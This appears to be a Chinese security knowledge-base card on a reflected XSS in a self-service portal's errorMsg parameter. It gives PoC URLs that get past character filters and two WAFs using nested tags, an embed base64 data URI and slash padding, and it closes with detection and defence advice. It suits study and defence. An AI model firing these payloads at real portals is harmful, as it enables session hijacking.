---
id: web-generic-xss-nested-tag-breakout-waf-length-padding-data-uri
title: 反射型 XSS 多层黑名单绕过：嵌套标签逃逸系统过滤、embed data URI 免事件执行、长串注释符填充绕过 WAF 长度盲区
type: scenario
domain: web
path: web/generic/xss
technique: xss-nested-tag-breakout-waf-length-truncation-data-uri
tags:
- xss
- reflected-xss
- waf
- bypass
- nested-tag
- data-uri
- base64
- length-truncation
- blacklist
- html-parser
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1246
  verified_at: '2026-12-14T11:57:58+08:00'
  notes: 已对照原文全文与全部27张图核对：errorMsg 反射点（login_self.jsf / login_self_mobile.jsf）、无防护实例 <svg onload=alert()> 弹窗、系统自带过滤仅拦引号/尖括号/反斜杠但 <input <table><a> 可逃逸出真实 a 标签（DOM 截图确认）、WAF-A 拦 on*/alert/javascript、<embed/src=data:text/html;base64,...> 绕 WAF-A 弹窗、WAF-B(WiseGrid /v5.0.6-412) 拦 embed 与 src="data"、A 填充仍 502 而长串 / 填充后正常返回并弹窗（图25-27），均与卡片一致。已修正一处表述：斜杠分隔避免的是空格分隔，属性值引号仍在。affected_versions 省略正确（RG-ENTERPRISE_4.21(p9) 仅为侦察信息，非受影响区间）；无 CVE。未复现。
url: /docs/web/generic/xss/web-generic-xss-nested-tag-breakout-waf-length-padding-data-uri/
draft: false
kb_aliases:
- 嵌套标签逃逸 XSS
- input table 尖括号绕过
- embed data:text/html base64 XSS
- WAF 长度截断绕过
- 注释符填充绕过 WAF
- WiseGrid XSS 绕过
- 锐捷 SAM 自助服务系统 XSS
---

## 一句话结论

当反射型 XSS 输出点被系统自带字符过滤与两层 WAF 依次拦截时，可以组合三种手法完成绕过：用嵌套标签（如 `<input <table><a>`）让浏览器解析器从"合法标签"内部逃逸出被黑名单的真实标签；用不依赖 `on*`/`alert`/`javascript` 的 `<embed src="data:text/html;base64,...">` 载荷执行 JS；再在被 WAF 拦截的 `src="data"` 之前填充超长注释符 `/`，触发网关的长度截断/解析盲区，最终成功弹窗。

## 原理

- **输出点**：登录失败页把 `errorMsg` 参数原样反射进错误信息面板（`<label id="ErrorMessagePanel" class="errorMessage">` 内的 HTML 上下文），未做 HTML 编码，直接提交 `<svg onload=alert()>` 即弹窗；同时会话 Cookie 未设置 HttpOnly，反射型 XSS 可进一步劫持会话。
- **系统自带过滤（第一层）**：对 `'`、`"`、`<>`、`\` 等关键字符有过滤提示，但它是字符串/标签黑名单而非 HTML 解析层校验——部分带尖括号的标签组合仍能通过。原文用 `<input <table><a>` 验证：浏览器解析器把第二个 `<` 当作 input 标签内部的内容、遇到 `>` 闭合后，后面的 `<a>` 成为真实元素（DOM 中可见逃逸出的 `<a></a>`），即"嵌套标签逃逸"。
- **WAF-A（第二层）**：拦截 `on` 开头的动作属性、`alert` 字符串与 `javascript` 字符串（`<input on=111>`、`<input onclick=alert()>` 均返回"访问禁止"）。绕过思路是不用事件处理器与敏感函数名：`<embed src="data:text/html;base64,<base64(<script>alert(1)</script>)>">` 通过 data URI 加载一个内嵌 HTML 文档执行脚本；标签名与属性用斜杠 `/` 分隔（`<embed/src=...`），不依赖空格分隔，base64 内容中不含任何被拦字符串。
- **WAF-B（第三层，WiseGrid /v5.0.6-412）**：在 WAF-A 规则之外还拦截 `embed` 标签本身以及 `src="data"`、`href="data"` 形式，直接提交 embed 载荷返回 502 Bad Gateway。绕过利用其"超长输入只检查前一段"的盲区：在会被拦截的 `src="data"` 之前插入大量无关字符；用字母 `A` 填充仍被拦（502），换成注释符 `/` 填充后，页面经过一段不寻常等待后正常返回，payload 执行成功——说明长串注释符使 WAF 的解析/匹配失效（长度截断或注释吞掉后续内容）。
- **本质**：三层防护都是字符串级黑名单（字符集、标签名、事件名、长度阈值），而浏览器按容错的 HTML 解析规则还原语义；只要解析结果与过滤规则看到的不一致，就能夹带出可执行载荷。

## 触发条件

- 存在反射型 XSS 输出点（如登录失败信息 `errorMsg` 参数）原样进入 HTML，未做上下文编码。
- 系统自带过滤只做字符/标签黑名单，且对嵌套标签组合失效。
- WAF 黑名单未覆盖 `embed` + data URI 组合（WAF-A），或虽有覆盖但存在超长输入截断/解析盲区（WAF-B）。
- 受害者点击构造的 URL；Cookie 无 HttpOnly 时可进一步劫持会话。

## 利用步骤

1. 探测输出点：`?errorMsg=1` 确认回显位置；`?errorMsg=<svg onload=alert()>` 在无防护实例直接弹窗。
2. 外网实例遇 WAF-A：FUZZ 标签发现 `<input <table>` 等嵌套组合不被系统过滤拦截，`<input <table><a>` 可逃逸出真实 `<a>` 标签。
3. 构造免事件载荷：`<input<table><embed/src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==" >`，绕过 WAF-A 弹窗成功（base64 解码为 `<script>alert(1)</script>`）。
4. 遇 WAF-B：确认其拦截 `embed` 与 `src="data"`；在敏感串前填充大量字符做长度测试，`A` 填充失败，`/` 注释符填充成功。
5. 最终 payload 在 `><embed` 前插入数百个 `/`，页面正常返回并弹窗。

## PoC

```text
# 基础反射确认（无 WAF 实例）
/selfservice/module/scgroup/web/login_self.jsf?errorMsg=<svg onload=alert()>&name=2

# 绕过 WAF-A：嵌套标签 + embed data URI
/selfservice/module/scgroup/web/login_self.jsf?errorMsg=<input<table><embed/src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==" >

# 绕过 WAF-B：在 ><embed 前填充长串注释符 /（原文实测为数百个 /，需按目标 WAF 阈值调整）
/selfservice/module/scgroup/web/login_self.jsf?errorMsg=<input<table////...////><embed/src="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==" >
```

说明：移动端同参数入口为 `login_self_mobile.jsf?errorMsg=`；payload 中的参数名与路径随目标部署变化，base64 内容可替换为任意 JS。

## 变体与关联

- 变体：填充字符可尝试 `//`、`#`、换行等注释符，先短后长二分测试 WAF 的截断阈值；`embed` 可换 `object`/`iframe` 的 data URI（视 WAF 规则）。
- 变体：`/src=` 用斜杠分隔属性可替换空格；base64 可换成 `data:text/html,<urlencoded html>` 或 SVG data URI。
- 关联：[[web-generic-xss-waf-cold-event-comma-operator-truncation]]（同为 WAF 黑名单绕过：该卡用冷门 HTML5 事件 + 逗号表达式 + 适配服务端 32 字符截断，本卡用嵌套标签 + data URI + 超长注释符触发 WAF 截断）。
- 关联：[[web-generic-xss-shortest-payload-script-src-idn-domain]]（斜杠分隔属性的最短载荷）、[[web-generic-xss-icecms-object-data-uri-stored-xss]]（object data URI 载荷形态）。
- 边界：输出点做 HTML 编码、CSP 禁止 `data:` 帧/内联脚本、WAF 对完整报文解析且无长度截断时失效。

## 检测与防御

- 检测：请求参数中出现 `<input<table`、`<embed/src=`、`data:text/html;base64`、超长连续 `/` 序列；WAF 拦截（502/访问禁止）后紧跟同 IP 的超长变体请求。
- 防御：服务端对输出点做上下文 HTML 编码；富文本用标签/属性白名单 sanitizer，禁止 `embed`/`object` 等载体与 data URI；部署 CSP 禁止内联与 `data:` 文档帧；WAF 改为解析后按完整报文匹配、不按长度截断；会话 Cookie 加 HttpOnly。
